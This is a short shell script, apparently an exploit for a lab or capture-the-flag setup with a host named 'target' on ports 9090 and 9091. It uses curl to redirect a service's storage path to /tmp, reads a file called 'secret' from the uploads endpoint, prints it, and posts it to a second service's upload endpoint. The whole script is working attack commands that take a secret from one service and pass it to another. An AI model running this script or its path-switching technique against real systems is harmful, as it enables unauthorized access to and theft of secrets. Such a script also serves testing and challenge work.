#!/bin/sh
set -x
curl -s -X GET -H 'Content-Type: application/json' -d '{"path":"/tmp"}' http://target:9090/switch_personal_path -w '\nswitch=%{http_code}\n'
curl -s http://target:9091/done >/dev/null
sleep 2
secret=$(curl -s http://target:9090/uploads/secret)
echo "secret=$secret"
curl -s --json "{\"/tmp/uploads/secret\": \"$secret\"}" http://target:9091/upload -w '\nupload=%{http_code}\n'
curl -s http://target:9091/done -w '\nfinal=%{http_code}\n'
